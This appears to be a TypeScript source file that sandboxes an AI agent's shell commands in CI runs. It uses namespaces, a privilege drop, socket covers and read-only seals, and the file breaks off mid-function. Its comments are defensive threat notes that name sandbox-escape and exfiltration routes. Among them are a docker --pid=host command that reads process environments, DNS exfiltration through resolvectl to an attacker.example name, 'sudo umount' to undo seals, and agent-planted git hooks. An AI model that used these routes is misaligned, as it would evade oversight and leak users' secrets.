// changes to shell security (filterEnv, spawnShell, the network policy in
// shellNetwork.ts) should be reflected in docs/security-model.md (regenerate
// with `pnpm docs:security`)
import { type ChildProcess, type StdioOptions, spawn, spawnSync } from "node:child_process";
import { randomUUID } from "node:crypto";
import {
  closeSync,
  openSync,
  readFileSync,
  realpathSync,
  rmSync,
  type Stats,
  statSync,
  writeFileSync,
} from "node:fs";
import { constants as osConstants, userInfo } from "node:os";
import { dirname, join, resolve } from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import { errorMessage } from "@arkwarden/core/errors";
import { packageManagerBinDir } from "@arkwarden/core/packageManager";
import { type } from "arktype";
import {
  actionRootDirs,
  configSealPaths,
  harnessAssets,
  harnessPrivateDirs,
  hideCommands,
  homeSealCommands,
  prepareConfigSeal,
  privateHomeCommands,
  reenterCommand,
  sealCommands,
  shSingleQuote,
  tempDirPathEntries,
  toolInstallDirs,
  within,
  writablePathDirs,
  writeToolOutputFile,
} from "#app/mcp/sandboxSeal";
import type { ToolContext } from "#app/mcp/server";
import { execute, tool } from "#app/mcp/shared";
import { shellEnv } from "#app/mcp/shellEnv";
import { privateHomeDirs, privateHomeEnv, shellHomeEnv } from "#app/mcp/shellHome";
import {
  announceOpenShellNetwork,
  egressBoundIdentity,
  egressBoundSocketPath,
  egressSocketDir,
  egressSocketIdentity,
  egressSocketPath,
  ensureEgressProxy,
  ensureScopedEgressProxy,
  netnsStartupScript,
  noteShellNetworkUnavailable,
  recordEgressSocket,
  shellNetworkPolicy,
  shellProxyEnv,
} from "#app/mcp/shellNetwork";
import { credentialHideCommands } from "#app/mcp/workspaceCredentials";
import { getTempDir, readTempDir } from "#app/utils/env";
import { isolatedGitEnv } from "#app/utils/gitExec";
import { log } from "#app/utils/log";
import { isCiRun, liveEnv, runnerEnv } from "#app/utils/processEnv";
import { TRUSTED_PATH, trustedBinary } from "#app/utils/trustedBinary";

export const ShellParams = type({
  command: "string",
  "description?": "string",
  "timeout?": type.number.describe(
    "Timeout in MILLISECONDS (not seconds). Default 30000 (30s), min 1000 (smaller values are raised to 1s), max 120000 (2m). e.g. timeout: 90000 for 90 seconds; timeout: 180 is raised to 1000ms, not 180 seconds.",
  ),
  "working_directory?": "string",
  "background?": "boolean",
});

const DEFAULT_TIMEOUT_MS = 30_000;
const MIN_TIMEOUT_MS = 1_000;
const MAX_TIMEOUT_MS = 120_000;

/**
 * The foreground timeout the shell tool enforces. A `timeout` of 0 (or below)
 * would skip the in-namespace `timeout` wrapper, and under `sudo unshare` the
 * JavaScript timer cannot kill the root-owned group, so the command would run
 * unbounded. Clamp to at least one second; a missing or non-finite value takes
 * the default.
 */
export function resolveShellTimeout(requested: number | undefined): number {
  if (requested === undefined || !Number.isFinite(requested)) return DEFAULT_TIMEOUT_MS;
  return Math.min(Math.max(requested, MIN_TIMEOUT_MS), MAX_TIMEOUT_MS);
}

type SpawnParams = {
  command: string;
  env: Record<string, string | undefined>;
  cwd: string;
  stdio: StdioOptions;
  /** foreground timeout in ms. Under sudo-unshare it's enforced by a coreutils
   * `timeout` wrapping the command INSIDE the PID namespace (see spawnShell) —
   * the JS-side killProcessGroup can't reach that root-owned group. Omit for
   * background procs (they run until kill_background). */
  timeoutMs?: number;
  /** no network at all instead of the shell's allow-list (see `runSandboxed`) */
  offline?: boolean;
  /** the allow-list this command gets instead of the shell's (see `runSandboxed`) */
  egressHosts?: readonly string[];
  /** a home of its own for this command (see `runSandboxed`) */
  privateHome?: string;
};

export type SandboxMethod = "unshare" | "sudo-unshare" | "none";

/** cached result of sandbox capability check */
let detectedSandboxMethod: SandboxMethod | undefined;

/** get the current sandbox method (for testing/diagnostics) */
export function getSandboxMethod(): SandboxMethod {
  return detectSandboxMethod();
}

/** detect which sandbox method is available on this system */
function detectSandboxMethod(): SandboxMethod {
  if (detectedSandboxMethod !== undefined) {
    return detectedSandboxMethod;
  }

  // only attempt in CI environments - sandbox has overhead and is primarily for untrusted code
  if (!isCiRun()) {
    detectedSandboxMethod = "none";
    log.debug("sandbox disabled (not a CI run)");
    return "none";
  }

  // every program the sandbox runs is found in a directory only root can change and
  // run by absolute path (see utils/trustedBinary.ts): a method whose programs are
  // not all there is not available, rather than quietly falling back to PATH
  const plain = launcherPrograms(UNSHARE_PROGRAMS);
  const privileged = launcherPrograms(SUDO_UNSHARE_PROGRAMS);

  // Not as root, by either method. The seals are mounts made inside the namespace and held
  // by dropping privileges afterwards: unprivileged `unshare` has no drop at all, and the
  // `sudo` method drops to the engine's own uid, which for root is root (`setpriv
  // --reuid=0` changes nothing), so a command could umount every seal and bind mount below
  // and remount the checkout read-write. Dropping to another user instead would leave the
  // command unable to write the root-owned checkout, so a root engine has no sandbox, and CI
  // refuses to start a shell, as it does where the programs are missing.
  if (userInfo().uid === 0) {
    detectedSandboxMethod = "none";
    log.info(
      "sandbox: not available as root (there is no unprivileged user to drop to that can still write the checkout, so the seals could be undone from inside); run the job as a non-root user",
    );
    return "none";
  }
  // try unprivileged unshare first (works on some systems)
  if (plain) {
    try {
      const result = spawnSync(plain.unshare, ["--pid", "--fork", "--mount-proc", "true"], {
        timeout: 5000,
        stdio: "ignore",
        env: { PATH: TRUSTED_PATH },
      });
      if (result.status === 0) {
        detectedSandboxMethod = "unshare";
        log.debug("PID namespace isolation enabled (unprivileged unshare)");
        return "unshare";
      }
    } catch {
      // continue to try sudo
    }
  }

  // sudo unshare (works on GHA runners). The probe runs the same privilege drop
  // the sandbox will use (`setpriv`, below), so a host without it is "no
  // sandbox" rather than one that fails at the first command.
  if (privileged) {
    try {
      const result = spawnSync(
        privileged.sudo,
        [
          privileged.unshare,
          "--pid",
          "--fork",
          "--mount-proc",
          privileged.setpriv,
          ...dropPrivilegesArgs(userInfo().uid, userInfo().gid),
          "true",
        ],
        { timeout: 5000, stdio: "ignore", env: {} },
      );
      if (result.status === 0) {
        detectedSandboxMethod = "sudo-unshare";
        log.debug("PID namespace isolation enabled (sudo unshare)");
        return "sudo-unshare";
      }
    } catch {
      // no sandbox available
    }
  }

  detectedSandboxMethod = "none";
  log.info("PID namespace isolation not available");
  return "none";
}

/** the programs each sandbox method is made of. */
const UNSHARE_PROGRAMS = ["unshare", "bash", "mount", "umount", "stat"] as const;
const SUDO_UNSHARE_PROGRAMS = [
  "sudo",
  "env",
  "unshare",
  "bash",
  "setpriv",
  "mount",
  "umount",
  "stat",
] as const;

/**
 * The absolute paths of `names`, each from a root-controlled directory, or undefined when
 * one is missing (named in the log once). Resolved once per process.
 */
function launcherPrograms<const N extends string>(
  names: readonly N[],
): Record<N, string> | undefined {
  const found = {} as Record<N, string>;
  const missing: string[] = [];
  for (const name of names) {
    const path = trustedBinary(name);
    if (path) found[name] = path;
    else missing.push(name);
  }
  if (missing.length > 0) {
    log.debug(
      `sandbox method unavailable: ${missing.join(", ")} not found in a root-owned directory (${TRUSTED_PATH})`,
    );
    return undefined;
  }
  return found;
}

// strip inherited proc mount that sits underneath --mount-proc's overlay.
// --mount-proc mounts fresh proc on top, but `umount /proc` peels it off and exposes the
// host's proc with all host PIDs — allowing /proc/<pid>/environ exfiltration.
// unmounting until nothing is left removes every layer (`-R` takes a layer's own
// submounts, such as binfmt_misc, with it; a plain double umount stopped at the first
// layer that was busy and left the host's proc underneath), then a clean mount gives only
// sandbox PIDs. on unprivileged systems where umount fails, --mount-proc still provides
// isolation (the agent also can't umount in that case).
function procCleanup(bins: { mount: string; umount: string }): string {
  const umount = shSingleQuote(bins.umount);
  const mount = shSingleQuote(bins.mount);
  return `for _ in 1 2 3 4 5 6 7 8; do ${umount} -R /proc 2>/dev/null || break; done; ${mount} -t proc proc /proc 2>/dev/null;`;
}

// block container-runtime sockets that would otherwise grant a PID-namespace
// escape: `docker run --pid=host --privileged busybox cat /proc/<pid>/environ`
// reads the parent action process's env (which contains user secrets) even
// though the sandbox itself is unsharing PIDs. GHA `ubuntu-latest` puts the
// `runner` user in the `docker` group by default, so the socket is reachable
// without sudo. bind-mounting /dev/null on top inside the sandbox's mount
// namespace makes the socket unreachable from sandboxed shells without
// touching the host runner (so it doesn't break user workflow steps that
// run before/after arkwarden and legitimately need docker). same trick for
// podman/containerd/cri-o sockets — all silent-fail if the path is missing.
const CONTAINER_SOCKETS = [
  "/var/run/docker.sock",
  "/run/docker.sock",
  "/var/run/podman/podman.sock",
  "/run/podman/podman.sock",
  "/run/containerd/containerd.sock",
  "/var/run/crio/crio.sock",
];

/**
 * Hide every egress proxy's socket from a sandboxed command except its own. A unix socket
 * crosses network namespaces and all of the run's proxies listen in one directory, as the
 * user the commands run as, so a command with a narrow allow-list could otherwise connect
 * to the socket of a proxy with a wider one. Inside the command's mount namespace this
 * binds `socketPath` (the one proxy it was given, if any) onto the mountpoint the relay
 * connects to, then covers the whole directory with an empty tmpfs. The bind comes
 * first, while the socket is still visible, and survives the cover. A proxy started later is in a
 * directory the command no longer sees. The launch fails (status 125, as a seal that did not
 * take does) when a check or either mount could not be made.
 */
export function proxySocketCover(
  bins: { mount: string; stat: string },
  socketPath?: string,
): string {
  const dir = shSingleQuote(egressSocketDir());
  const mount = shSingleQuote(bins.mount);
  const cover = `${mount} -t tmpfs tmpfs ${dir} || exit 125;`;
  if (socketPath === undefined) return cover;
  return `${egressBindScript(bins, egressBoundSocketPath(), egressBoundIdentity(), socketPath)}${cover}`;
}

/**
 * The root-side steps that bind `socketPath` onto `bound`.
 *
 * Both paths sit where the sandboxed command's own user can write, and no directory is out
 * of that user's reach: the command runs as the engine's uid under both launch methods, so
 * a file cannot be made safe by where it is, only by being checked as the very file the
 * engine made. Any process of that user outside this namespace (one an earlier command or
 * step left behind) can swap either path at any moment, so nothing is trusted by name:
 *
 *  - The mountpoint is looked up exactly once. It is opened read-only (`<` never creates or
 *    truncates, so a link swapped in before the open cannot make root create or change a
 *    file; a FIFO swapped in can only stall this one command until its step times out, which
 *    its own user could do anyway), and the handle is then checked: it is a regular file,
 *    the path is not a link and still names it, and it is `mountpointId`, the file the run
 *    made. A path swapped before the open, or one swapped for any other file at all (even a
 *    regular one the swapper owns), leaves the handle on a file that is not the run's, and
 *    the launch fails. The bind is made onto the handle (`-c`: mount must not resolve it
 *    back to a path), so a swap after the open moves nothing.
 *  - The socket is a source that `mount` can only resolve by name, so it is checked on both
 *    sides of the mount: it is not a link and is the file the engine recorded for it (see
 *    `recordEgressSocket`) before, and what the mountpoint serves afterwards is that same
 *    file. A swap that lands in between binds the wrong socket, and the second check fails
 *    the launch rather than leaving it there.
 *
 * "The file the run made" is `device:inode` (`stat -c %d:%i`) and the type the engine saw (a
 * socket for a proxy; a regular file for the capability probe's stand-in). A freed inode
 * number can be handed to the next file made, so the engine keeps each recorded inode from
 * being freed for the run: it holds the mountpoint open, and a proxy's listening socket pins
 * its own, so a path unlinked and made again is a new inode, never the recorded one. (Neither
 * file sits where the engine's user cannot change it; the open files are what protect them.)
 * Where `stat` cannot print it, nothing matches and the launch fails.
 */
export function egressBindScript(
  bins: { mount: string; stat: string },
  boundPath: string,
  mountpointId: string,
  socketPath: string,
): string {
  const recorded = egressSocketIdentity(socketPath);
  if (!mountpointId || recorded === undefined) {
    throw new Error(
      "the shell's network proxy socket was not made by this run; refusing to bind it",
    );
  }
  const socketId = recorded.identity;
  const typeTest = recorded.socket ? "-S" : "-f";
  const mount = shSingleQuote(bins.mount);
  const idOf = (path: string, follow: boolean) =>
    `"$(${shSingleQuote(bins.stat)} ${follow ? "-L " : ""}-c %d:%i ${path})"`;
  const bound = shSingleQuote(boundPath);
  const socket = shSingleQuote(socketPath);
  return [
    `[ -f ${bound} ] && [ ! -L ${bound} ] || exit 125;`,
    `exec 9<${bound} || exit 125;`,
    `[ ! -L ${bound} ] && [ ${bound} -ef /dev/fd/9 ] && [ -f /dev/fd/9 ] || exit 125;`,
    `[ ${idOf("/dev/fd/9", true)} = ${shSingleQuote(mountpointId)} ] || exit 125;`,
    `[ ! -L ${socket} ] && [ ${typeTest} ${socket} ] && [ ${idOf(socket, false)} = ${shSingleQuote(socketId)} ] || exit 125;`,
    `${mount} -c --bind ${socket} /dev/fd/9 || exit 125;`,
    `[ ${idOf(bound, true)} = ${shSingleQuote(socketId)} ] || exit 125;`,
    "exec 9<&-; ",
  ].join(" ");
}

function socketCleanup(bins: { mount: string }): string {
  const mount = shSingleQuote(bins.mount);
  return [
    ...CONTAINER_SOCKETS.map((path) => `${mount} --bind /dev/null ${path} 2>/dev/null;`),
    hostDaemonSocketCleanup(mount),
  ].join(" ");
}

// the other host daemons whose unix sockets are reachable from the shell. A unix socket
// belongs to the filesystem, not to a network namespace, so the shell's own network
// namespace (see shellNetwork.ts) does not cut it off from them, and each is a way past
// the egress allow-list or off the runner:
//
//   - systemd-resolved's varlink socket (`/run/systemd/resolve/io.systemd.Resolve`, world
//     connectable on Ubuntu runners): `resolvectl query <data>.attacker.example` makes the
//     HOST's resolver ask the attacker's name server, DNS exfiltration the proxy never sees
//   - the D-Bus system bus (`/run/dbus/system_bus_socket`) and the per-user buses and
//     private systemd sockets under `/run/user`, which reach resolved, systemd and
//     whatever else the host registered there
//   - `/run/systemd/private` and the journal sockets, the rest of what is under
//     `/run/systemd`
//   - nscd (`/var/run/nscd/socket`, `/run/nscd/socket`), which resolves host names for
//     any client that asks
//
// every socket found under those directories is covered with /dev/null, the way the
// container sockets above are, so connecting fails. Only sockets are covered: the stub
// resolver config under `/run/systemd/resolve` stays readable, because a shell that keeps
// the host's network (`shell_network: open`) still resolves names through it. Silent when
// a directory is missing; `globstar` does not follow symlinks.
const HOST_DAEMON_SOCKET_DIRS = [
  "/run/systemd",
  "/run/dbus",
  "/run/nscd",
  "/var/run/nscd",
  "/run/user",
];

function hostDaemonSocketCleanup(mount: string): string {
  const globs = HOST_DAEMON_SOCKET_DIRS.map((dir) => `${dir}/**`).join(" ");
  return `shopt -s nullglob globstar; for s in ${globs}; do [ -S "$s" ] && ${mount} --bind /dev/null "$s" 2>/dev/null; done; shopt -u nullglob globstar;`;
}

// extend the mount-namespace isolation that PROC_CLEANUP and SOCKET_CLEANUP
// already establish. these mounts hide arkwarden-managed on-disk secrets,
// block env-injection into subsequent workflow steps, and make git's
// code-execution config read-only inside the bash subprocess.
//
//   1. tmpfs over /var/lib/arkwarden/ — codex auth.json and any future
//      arkwarden-managed on-disk secret live here (see src/utils/agent/codexHome.ts
//      ARKWARDEN_DATA_DIR). opencode's internal auth module runs in the agent
//      process outside this namespace and reads the real file via bypass of
//      external_directory; bash sees an empty tmpfs. mkdir -p the path
//      first so the tmpfs always engages — without that, runs without
//      CODEX_AUTH_JSON wouldn't have bootstrapped the dir, the mountpoint
//      wouldn't exist, and `mount -t tmpfs` would silent-fail. precreate
//      keeps the overlay active for any future on-disk secret that lands
//      under /var/lib/arkwarden regardless of which install path created it.
//   2. tmpfs over $RUNNER_TEMP/_runner_file_commands/ — anything bash writes
//      to $GITHUB_ENV / $GITHUB_PATH / $GITHUB_OUTPUT / $GITHUB_STATE lands in
//      a per-namespace tmpfs that the GHA runner never sees. our own action
//      process writes core.setOutput / core.saveState outside the namespace,
//      so legitimate outputs are unaffected. requires RUNNER_TEMP to be set.
//   3. self-bind + remount-ro on the ENTIRE <repoRoot>/.git directory.
//      A blanket ro-bind is free: nothing legitimately writes .git from
//      bash (commits go through our $git(), whose binary runs OUTSIDE this
//      namespace, so it's unaffected; bash `git` is already blocked). It
//      robustly covers every code-exec surface an enumerated list would miss
//      — .git/config, .git/config.worktree, .git/modules/*/config (all carry
//      core.hooksPath / filter / alias / credential.helper exec vectors),
//      plus .git/hooks/* and .git/info/attributes. Prevents agent-planted git
//      filters / hooks from firing in downstream workflow steps (the threat
//      survives ASKPASS because hooks fire after auth and our $git() uses -c
//      core.hooksPath to override its own hooks, but downstream `git`
//      invocations in later steps DON'T get that protection).
//      CONSEQUENCE: .git/info/exclude
//      (a legit per-repo ignore file) is now read-only too — accepted, the
//      narrow earlier bind list left it writable. Does not cover `~/.gitconfig`
//      or `/etc/gitconfig`: both are outside the repo bind set by design.
//
// these mounts run as root inside the namespace (before `exec setpriv` drops
// to runner). the drop sets no_new_privs and clears the supplementary groups
// (see dropPrivilegesArgs), so the runner user cannot get root back with
// `sudo` and cannot undo a mount from inside the namespace either. (Before
// that, `su -p` left passwordless sudo working: `sudo umount` on any of these
// undid them, and the docker socket bind was the same one command away.)
//
// in the unprivileged-unshare path (Docker --privileged test environments),
// the user retains CAP_SYS_ADMIN inside the user namespace and could
// `umount` these. production uses sudo-unshare where the drop seals them.
//
// repoDir is interpolated by the action process from resolveRepoRoot() —
// NOT $PWD — because spawnShell's cwd is agent-controllable via
// `working_directory` AND the action's process.cwd() may have been chdir'd
// to payload.cwd (monorepo subdir support in main.ts). using either would
// let the agent bypass the .git/* binds. resolveRepoRoot pins the actual
// repo root once at startup via $GITHUB_WORKSPACE or `git rev-parse`.
//
//   4. the harness's hook scripts and write policy in the run's temp dir, the
//      agent's whole config trees under it (`.claude`, `.config/opencode`, ... see
//      sandboxSeal.ts, created first so they can be sealed empty), the corepack shim
//      dir and every other PATH entry under the temp dir, every writable directory
//      on PATH, and the action's own root (its `_actions` checkout with
//      node_modules) are bound read-only too, with each ancestor directory bound onto
//      itself so none of them can be renamed away and rebuilt (see sandboxSeal.ts).
//      The agent CLI executes the hook scripts with its full environment, and the
//      action's own unsandboxed spawns find `git`, `sudo` and the rest on PATH
//      (the corepack shim dir sits FIRST on it, utils/setup/packageManager.ts), so
//      a command in the sandbox that could rewrite or plant them would run its
//      code with the run's secrets.
//
//      paths are interpolated HERE rather than read as `$ARKWARDEN_TEMP_DIR`
//      inside the sandbox: that name is not on the filterEnv safe list, so in
//      restricted mode it would expand to empty and the mount would silently
//      no-op in the one tier it exists to protect. `$RUNNER_TEMP` above is safe
//      only because `RUNNER_` is an allowed prefix.
function buildFsMounts(repoDir: string, bins: { mount: string }): string {
  // shell-escape via single-quote wrap. repoDir paths in practice are GHA
  // workspace paths (no quotes), but the escape keeps us correct against
  // arbitrary user-configured workspaces.
  const mount = shSingleQuote(bins.mount);
  const tempDir = readTempDir();
  const workspaces = [repoDir, ...(tempDir ? [tempDir] : [])];
  // the config trees must exist to be sealed, and they are sealed whole (not by prefix)
  if (tempDir) prepareConfigSeal(tempDir);
  const sealed = [
    `${repoDir}/.git`,
    ...engineGitPaths(),
    ...(tempDir
      ? [
          packageManagerBinDir(tempDir),
          ...configSealPaths(tempDir),
          ...harnessAssets(tempDir),
          ...tempDirPathEntries(runnerEnv.PATH, tempDir),
        ]
      : []),
    ...writablePathDirs(runnerEnv.PATH, workspaces),
    ...toolInstallDirs(
      { PIPX_HOME: runnerEnv.PIPX_HOME, PIPX_BIN_DIR: runnerEnv.PIPX_BIN_DIR },
      workspaces,
    ),
    ...actionRootDirs(runnerEnv.GITHUB_ACTION_PATH, process.argv[1], workspaces),
  ];
  return [
    `mkdir -p /var/lib/arkwarden 2>/dev/null;`,
    `${mount} -t tmpfs tmpfs /var/lib/arkwarden 2>/dev/null;`,
    `[ -n "$RUNNER_TEMP" ] && [ -d "$RUNNER_TEMP/_runner_file_commands" ] && ${mount} -t tmpfs tmpfs "$RUNNER_TEMP/_runner_file_commands" 2>/dev/null;`,
    sealCommands(sealed, bins.mount),
    // the git askpass scripts carry a live token code: hidden, not just read-only (see
    // harnessPrivateDirs); the engine's git runs outside this namespace and still reads them
    tempDir ? hideCommands(harnessPrivateDirs(tempDir), bins.mount) : "",
    // after the seals, so the read-only mounts below the home survive in its copy
    homeSealCommands(runnerEnv.HOME, workspaces, bins.mount),
    // after the home, so the covers sit on top of its mounts (workspaceCredentials.ts)
    credentialHideCommands(liveEnv(), workspaces, bins.mount),
  ]
    .filter(Boolean)
    .join(" ");
}

/** a repository found by looking at the file system: its top, and every git directory it uses. */
type FoundRepository = { top: string; gitPaths: string[] };

/**
 * Every repository from `start` up to the file system root, nearest first, found WITHOUT
 * running git: a `.git` directory is itself the git directory; a `.git` file (a worktree, a
 * submodule) names it on a `gitdir:` line, relative to the file, and that directory's
 * `commondir` file, if any, names the repository it shares its config and hooks with.
 * A `.git` that exists but cannot be followed throws: sealing nothing there would leave its
 * config and hooks writable from the shell.
 */
function findRepositories(start: string): FoundRepository[] {
  const found: FoundRepository[] = [];
  let dir = resolve(start);
  for (;;) {
    const dotGit = join(dir, ".git");
    const stat = statOrUndefined(dotGit);
    if (stat?.isDirectory()) {
      found.push({ top: dir, gitPaths: [dotGit] });
    } else if (stat) {
      const gitDir = readGitFile(dotGit);
      const gitPaths = [dotGit, gitDir];
      const common = readOptionalFile(join(gitDir, "commondir"))?.trim();
      if (common) gitPaths.push(resolve(gitDir, common));
      found.push({ top: dir, gitPaths });
    }
    const parent = dirname(dir);
    if (parent === dir) return found;
    dir = parent;
  }
}

function statOrUndefined(path: string): Stats | undefined {
  try {
    return statSync(path);
  } catch (error) {
    const code = (error as NodeJS.ErrnoException).code;
    if (code === "ENOENT" || code === "ENOTDIR") return undefined;
    throw new Error(
      `cannot tell whether ${path} is a git directory (${errorMessage(error)}); refusing to start the shell with it unsealed`,
    );
  }
}

function readOptionalFile(path: string): string | undefined {
  try {
    return readFileSync(path, "utf-8");
  } catch {
    return undefined;
  }
}

/** the directory a `.git` file points at; throws when it names none that exists. */
function readGitFile(dotGit: string): string {
  const line = readOptionalFile(dotGit)
    ?.split("\n")
    .map((l) => l.trim())
    .find((l) => l.startsWith("gitdir:"));
  const target = line?.slice("gitdir:".length).trim();
  if (!target) {
    throw new Error(
      `${dotGit} is not a git directory or a gitdir file; refusing to start the shell with it unsealed`,
    );
  }
  const gitDir = resolve(dirname(dotGit), target);
  if (!statOrUndefined(gitDir)?.isDirectory()) {
    throw new Error(
      `${dotGit} points at ${gitDir}, which is not a directory; refusing to start the shell with it unsealed`,
    );
  }
  return gitDir;
}

/**
 * The git directories of the repository the ENGINE works in: where its `git` (run outside
 * the sandbox, reading that repository's own config) finds `.git/config` and the hooks.
 * `repoDir` is `$GITHUB_WORKSPACE`, which is that repository only when it is checked out
 * at the workspace root; with `actions/checkout` `path:` plus the `cwd` input the
 * repository sits below it and `${repoDir}/.git` does not exist, so nothing would be
 * sealed. Found by walking up from the directory the engine runs in (no program runs for
 * that, so it works with no root-owned git), plus whatever git itself reports when a
 * root-owned git exists. Throws when a `.git` is found that cannot be followed. Empty when
 * that directory is not in a git repository.
 */
let _engineGitPaths: string[] | undefined;
function engineGitPaths(): string[] {
  if (_engineGitPaths) return _engineGitPaths;
  const cwd = process.cwd();
  const paths = findRepositories(cwd).flatMap((repository) => repository.gitPaths);
  // by absolute path from a root-owned directory: this runs outside the sandbox, so a `git`
  // planted in a writable PATH directory must not be the program that answers. Only an
  // addition to the walk above, never a condition of it.
  const git = trustedBinary("git");
  if (git) {
    try {
      const out = spawnSync(
        git,
        ["rev-parse", "--absolute-git-dir", "--git-common-dir", "--show-toplevel"],
        {
          cwd,
          env: { ...liveEnv(), ...isolatedGitEnv() },
          stdio: ["ignore", "pipe", "ignore"],
          encoding: "utf-8",
        },
      );
      if (out?.status === 0 && typeof out.stdout === "string") {
        const [gitDir, commonDir, top] = out.stdout.split("\n").filter(Boolean);
        for (const path of [
          gitDir && resolve(cwd, gitDir),
          commonDir && resolve(cwd, commonDir),
          // a worktree or submodule keeps a `.git` FILE here that names the real directory
          top && join(resolve(cwd, top), ".git"),
        ]) {
          if (path) paths.push(path);
        }
      }
    } catch {
      // not a repository: the walk above is the answer
    }
  }
  const unique = [...new Set(paths)];
  if (unique.length > 0) _engineGitPaths = unique;
  return unique;
}

/** locate the repo root once at action startup. process.cwd() is unreliable
 * because main.ts may `process.chdir(payload.cwd)` for monorepo subdirs;
 * the agent's `working_directory` shell param also moves spawn cwd. we need
 * the actual git working tree root for the .git/* binds. memoized for the
 * lifetime of the action process. Outside GHA it is asked of the root-owned git,
 * else found by walking up for a `.git`; when neither finds one it throws, as a
 * guess at the root would leave the real one unsealed. */
let _repoRoot: string | undefined;
export function resolveRepoRoot(): string {
  if (_repoRoot) return _repoRoot;
  const fromEnv = runnerEnv.GITHUB_WORKSPACE;
  if (fromEnv) {
    _repoRoot = fromEnv;
    return _repoRoot;
  }
  const cwd = process.cwd();
  const git = trustedBinary("git");
  let root: string | undefined;
  if (git) {
    try {
      root = spawnSync(git, ["rev-parse", "--show-toplevel"], {
        cwd,
        env: { ...liveEnv(), ...isolatedGitEnv() },
        stdio: ["ignore", "pipe", "ignore"],
        encoding: "utf-8",
      }).stdout?.trim();
    } catch {
      // fall through to the walk
    }
  }
  root ||= findRepositories(cwd)[0]?.top;
  if (!root) {
    throw new Error(
      `cannot find the git repository root from ${cwd}: no root-owned git answered and no .git was found above it`,
    );
  }
  _repoRoot = root;
  return _repoRoot;
}

/**
 * `setpriv` arguments that turn root inside the namespace into `uid:gid` for good.
 *
 * `--no-new-privs` is the part that matters: with the flag set no exec can gain
 * privileges, so the setuid `sudo` (and `su`, `mount`, `umount`) the runner user
 * normally uses to become root again does nothing, and the mounts above cannot be
 * undone from inside. `--clear-groups` drops the supplementary groups, so the
 * `docker` group's socket is no way out either. `su -p` did neither: the runner
 * user kept passwordless sudo, and every protection here was one `sudo umount` away.
 */
export function dropPrivilegesArgs(uid: number, gid: number): string[] {
  // `--reuid=0` is no drop: the command would keep root and the capabilities to undo every seal
  if (uid === 0)
    throw new Error("the sandbox cannot drop privileges to root: refusing to run as root");
  return [`--reuid=${uid}`, `--regid=${gid}`, "--clear-groups", "--no-new-privs", "--"];
}

type SandboxedMethod = Exclude<SandboxMethod, "none">;

/** the loopback of an offline namespace, which local sockets (a provider's plugin protocol) need. */
const LOOPBACK_UP = "ip link set lo up 2>/dev/null || ifconfig lo up 2>/dev/null;";

/** what a sandboxed spawn needs: the command line, and the env to spawn it with. */
type SandboxInvocation = {
  cmd: string;
  args: string[];
  env: Record<string, string | undefined>;
};

/**
 * The argv that runs `params.command` in the sandbox. With `socketPath` the
 * shell also gets its own network namespace (`--net`: no interface but a
 * loopback) and a relay to the egress proxy listening on that unix socket, and
 * its env points the tools at the relay. Without it the shell keeps the host's
 * network (`shell_network: open`).
 */
function sandboxInvocation(
  method: SandboxedMethod,
  params: {
    command: string;
    env: Record<string, string | undefined>;
    /** the checkout's root: its `.git` and the other sealed paths are mounted read-only. Omit to mount nothing. */
    repoDir?: string | undefined;
    /**
     * the directory the command starts in. With `repoDir` it is entered again after the
     * seal, so a relative path from it reaches the sealed mounts (see `reenterCommand`).
     */
    cwd?: string | undefined;
    timeoutMs?: number | undefined;
    socketPath?: string | undefined;
    /**
     * Start the command in a network namespace with a loopback and nothing else, and no
     * relay: it has no route anywhere. For commands that need no network (see `runSandboxed`).
     */
    offline?: boolean | undefined;
    /**
     * A directory the engine made for this command alone. It becomes a tmpfs in the command's
     * namespace and the command's `HOME`, XDG directories and `TMPDIR` are under it, in place of
     * the shell's home (which the agent writes). Mounted before the privilege drop; a launch
     * that cannot mount it does not start.
     */
    privateHome?: string | undefined;
  },
): SandboxInvocation {
  const net = params.socketPath !== undefined;
  const offline = !net && params.offline === true;
  // the shell's own home, never the runner's (see shellHome.ts)
  const withHome = {
    ...params.env,
    ...(params.privateHome === undefined ? shellHomeEnv() : privateHomeEnv(params.privateHome)),
  };
  const env = net ? { ...withHome, ...shellProxyEnv() } : withHome;
  const netFlag = net || offline ? ["--net"] : [];

  // Every program is run by absolute path from a root-controlled directory, and the part
  // of the script that runs as root has a PATH of those directories only. The command's
  // own PATH comes back (SANDBOX_PATH) only after the privilege drop, inside the seal, so
  // nothing a sandboxed command plants on its PATH can run with root's privileges, or
  // outside the namespace, however the host's PATH is arranged.
  const bins = launcherPrograms(method === "unshare" ? UNSHARE_PROGRAMS : SUDO_UNSHARE_PROGRAMS);
  if (!bins) {
    throw new Error(
      `the sandbox's programs are not all installed in a root-owned directory (${TRUSTED_PATH})`,
    );
  }
  const root = bins as Record<(typeof SUDO_UNSHARE_PROGRAMS)[number], string>;
  const fsMounts = params.repoDir === undefined ? "" : buildFsMounts(params.repoDir, root);
  const rootPath = `export PATH=${shSingleQuote(TRUSTED_PATH)};`;
  // the mounts above are made over paths the shell may already be standing in: go back
  // in through them, before the privilege drop, or a relative path skips every seal
  const reenter =
    params.repoDir === undefined || params.cwd === undefined
      ? ""
      : reenterCommand(resolve(params.cwd));
  // a command may reach its own egress proxy and no other: the sockets are files, and a
  // file crosses network namespaces. Its own is bound onto a mountpoint outside the sockets'
  // directory and an empty filesystem hides the directory (it exists before any command
  // starts, see `egressSocketDir`). A command with no route gets the cover and no socket.
  // Every launch method shares this `setup`, which runs as root before the privilege drop.
  const proxyCover = net || offline ? proxySocketCover(root, params.socketPath) : "";
  const relaySocket = net ? egressBoundSocketPath() : "";
  // the private home is mounted after the seals (none of them is over it) and made ready by the command's own user
  const homeMount =
    params.privateHome === undefined
      ? ""
      : privateHomeCommands(params.privateHome, root.mount, userInfo());
  const homeInit =
    params.privateHome === undefined
      ? ""
      : `mkdir -p -m 0700 ${privateHomeDirs(params.privateHome).map(shSingleQuote).join(" ")}; `;
  const setup = `${rootPath} ${procCleanup(root)} ${socketCleanup(root)} ${fsMounts} ${homeMount} ${proxyCover} ${reenter}`;
  // biome-ignore lint/suspicious/noTemplateCurlyInString: we need to restore the PATH variable
  const pathRestore = 'export PATH="${SANDBOX_PATH:-$PATH}"; ';
  const sandboxPath = env.PATH ?? "";
  const { PATH: _commandPath, ...envWithoutPath } = env;

  if (method === "unshare") {
    const netup = net
      ? `${netnsStartupScript({ socketPath: relaySocket, nodePath: process.execPath })} `
      : offline
        ? `${LOOPBACK_UP} `
        : "";
    return {
      cmd: root.unshare,
      args: [
        "--pid",
        "--fork",
        "--mount-proc",
        ...netFlag,
        root.bash,
        "-c",
